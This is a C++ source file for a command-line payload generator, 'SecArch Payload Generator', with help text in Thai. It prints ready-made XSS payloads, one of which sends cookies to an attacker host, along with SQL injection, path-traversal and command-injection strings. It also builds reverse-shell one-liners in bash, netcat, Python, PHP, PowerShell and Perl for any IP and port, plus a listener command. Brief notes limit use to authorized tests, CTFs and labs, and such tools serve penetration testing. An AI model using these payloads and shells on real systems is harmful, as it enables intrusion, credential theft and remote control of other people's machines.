#include <iostream>
#include <string>
#include <vector>
#include <map>
#include <algorithm>

const std::string RED    = "\033[0;31m";
const std::string GREEN  = "\033[0;32m";
const std::string YELLOW = "\033[1;33m";
const std::string CYAN   = "\033[0;36m";
const std::string BOLD   = "\033[1m";
const std::string RESET  = "\033[0m";

struct Payload {
    std::string label;
    std::string value;
};

const std::vector<Payload> XSS = {
    {"Basic alert",        "<script>alert(1)</script>"},
    {"IMG onerror",        "<img src=x onerror=alert(1)>"},
    {"SVG onload",         "<svg/onload=alert(1)>"},
    {"Body onload",        "<body onload=alert(1)>"},
    {"Attribute break",    "\"><script>alert(1)</script>"},
    {"JS URI",             "javascript:alert(1)"},
    {"Event handler",      "<a href=# onclick=alert(1)>x</a>"},
    {"Encoded angle",      "%3Cscript%3Ealert(1)%3C/script%3E"},
    {"Cookie steal (demo)","<script>new Image().src='http://LHOST/?c='+document.cookie</script>"},
    {"Polyglot",           "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//"},
};

const std::vector<Payload> SQLI = {
    {"Auth bypass",        "' OR '1'='1"},
    {"Auth bypass comment","admin'--"},
    {"Union select",       "' UNION SELECT NULL,NULL,NULL-- -"},
    {"Error based",        "' AND extractvalue(1,concat(0x7e,version()))-- -"},
    {"Boolean blind",      "' AND 1=1-- -"},
    {"Time blind (MySQL)", "' AND SLEEP(5)-- -"},
    {"Time blind (MSSQL)", "'; WAITFOR DELAY '0:0:5'-- -"},
    {"Stacked query",      "'; DROP TABLE users-- -"},
    {"Column count",       "' ORDER BY 5-- -"},
    {"Version fingerprint","' UNION SELECT @@version-- -"},
};

const std::vector<Payload> LFI = {
    {"Unix passwd",        "../../../../etc/passwd"},
    {"Null byte",          "../../../../etc/passwd%00"},
    {"Encoded traversal",  "..%2f..%2f..%2fetc%2fpasswd"},
    {"PHP filter",         "php://filter/convert.base64-encode/resource=index.php"},
    {"Proc self environ",  "../../../../proc/self/environ"},
    {"Log poisoning",      "../../../../var/log/apache2/access.log"},
    {"Windows hosts",      "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts"},
};

const std::vector<Payload> CMDI = {
    {"Semicolon",          "; id"},
    {"Pipe",               "| id"},
    {"AND",                "&& id"},
    {"Backticks",          "`id`"},
    {"Subshell",           "$(id)"},
    {"Newline",            "%0aid"},
    {"Nested",             "; cat /etc/passwd; #"},
};

void print_banner() {
    std::cout << CYAN << BOLD << R"(
  ██████╗  █████╗ ██╗   ██╗██╗      ██████╗  █████╗ ██████╗
  ██╔══██╗██╔══██╗╚██╗ ██╔╝██║     ██╔═══██╗██╔══██╗██╔══██╗
  ██████╔╝███████║ ╚████╔╝ ██║     ██║   ██║███████║██║  ██║
  ██╔═══╝ ██╔══██║  ╚██╔╝  ██║     ██║   ██║██╔══██║██║  ██║
  ██║     ██║  ██║   ██║   ███████╗╚██████╔╝██║  ██║██████╔╝
  ╚═╝     ╚═╝  ╚═╝   ╚═╝   ╚══════╝ ╚═════╝ ╚═╝  ╚═╝╚═════╝
        SecArch Payload Generator v1.0
)" << RESET << "\n";
}

void print_help(const std::string& prog) {
    std::cout << BOLD << "Usage:\n" << RESET
              << "  " << prog << " [option] [args]\n\n"
              << BOLD << "Options:\n" << RESET
              << "  --xss                    payload สำหรับทดสอบ Cross-Site Scripting\n"
              << "  --sqli                   payload สำหรับทดสอบ SQL Injection\n"
              << "  --lfi                    payload สำหรับทดสอบ Local File Inclusion\n"
              << "  --cmdi                   payload สำหรับทดสอบ Command Injection\n"
              << "  --revshell <ip> <port>   สร้าง reverse shell หลายภาษา\n"
              << "  --list                   แสดงทุก category ที่มี\n"
              << "  --help                   แสดง help\n\n"
              << BOLD << "Examples:\n" << RESET
              << "  ./payloadgen --xss\n"
              << "  ./payloadgen --sqli\n"
              << "  ./payloadgen --revshell 10.10.14.5 4444\n\n"
              << YELLOW
              << "  หมายเหตุ: ใช้กับระบบที่ได้รับอนุญาตเท่านั้น (authorized testing / CTF / lab)\n"
              << RESET << "\n";
}

void print_category(const std::string& title, const std::vector<Payload>& list) {
    std::cout << "\n" << BOLD << CYAN << "  " << title << RESET << "\n";
    std::cout << CYAN << std::string(60, '-') << RESET << "\n\n";
    for (const auto& p : list) {
        std::cout << "  " << YELLOW << p.label << RESET << "\n";
        std::cout << "    " << GREEN << p.value << RESET << "\n\n";
    }
    std::cout << YELLOW
              << "  [i] ใช้เพื่อการทดสอบที่ได้รับอนุญาตเท่านั้น\n"
              << RESET << "\n";
}

void gen_revshell(const std::string& ip, const std::string& port) {
    std::cout << "\n" << BOLD << CYAN << "  Reverse Shells -> " << ip << ":" << port << RESET << "\n";
    std::cout << CYAN << std::string(60, '-') << RESET << "\n\n";

    std::vector<Payload> shells = {
        {"Bash TCP",
            "bash -i >& /dev/tcp/" + ip + "/" + port + " 0>&1"},
        {"Bash UDP",
            "sh -i >& /dev/udp/" + ip + "/" + port + " 0>&1"},
        {"Netcat",
            "nc -e /bin/sh " + ip + " " + port},
        {"Netcat (no -e)",
            "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc " + ip + " " + port + " >/tmp/f"},
        {"Python3",
            "python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"" + ip +
            "\"," + port + "));[os.dup2(s.fileno(),f) for f in(0,1,2)];pty.spawn(\"/bin/sh\")'"},
        {"PHP",
            "php -r '$s=fsockopen(\"" + ip + "\"," + port + ");exec(\"/bin/sh -i <&3 >&3 2>&3\");'"},
        {"PowerShell",
            "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('" + ip + "'," + port +
            ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0)"
            "{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);"
            "$sb=([Text.Encoding]::ASCII).GetBytes($r);$s.Write($sb,0,$sb.Length);$s.Flush()}\""},
        {"Perl",
            "perl -e 'use Socket;$i=\"" + ip + "\";$p=" + port +
            ";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));connect(S,sockaddr_in($p,inet_aton($i)));"
            "open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");'"},
    };

    for (const auto& s : shells) {
        std::cout << "  " << YELLOW << s.label << RESET << "\n";
        std::cout << "    " << GREEN << s.value << RESET << "\n\n";
    }

    std::cout << BOLD << "  Listener:\n" << RESET
              << "    " << GREEN << "nc -lvnp " << port << RESET << "\n\n"
              << YELLOW
              << "  [i] ใช้กับ target ที่ได้รับอนุญาตเท่านั้น\n"
              << RESET << "\n";
}

void list_all() {
    print_category("XSS Payloads", XSS);
    print_category("SQL Injection Payloads", SQLI);
    print_category("LFI Payloads", LFI);
    print_category("Command Injection Payloads", CMDI);
}

int main(int argc, char* argv[]) {
    print_banner();
    if (argc < 2) { print_help(argv[0]); return 0; }
    std::string arg = argv[1];

    if (arg == "--help" || arg == "-h") { print_help(argv[0]); return 0; }
    if (arg == "--xss")  { print_category("XSS Payloads", XSS);            return 0; }
    if (arg == "--sqli") { print_category("SQL Injection Payloads", SQLI); return 0; }
    if (arg == "--lfi")  { print_category("LFI Payloads", LFI);            return 0; }
    if (arg == "--cmdi") { print_category("Command Injection Payloads", CMDI); return 0; }
    if (arg == "--list") { list_all();                                     return 0; }
    if (arg == "--revshell") {
        if (argc < 4) {
            std::cerr << RED << "[x] " << RESET << "ใช้งาน: --revshell <ip> <port>\n";
            return 1;
        }
        gen_revshell(argv[2], argv[3]);
        return 0;
    }

    std::cerr << RED << "[x] " << RESET << "ไม่รู้จัก option: " << arg << "\n";
    return 1;
}
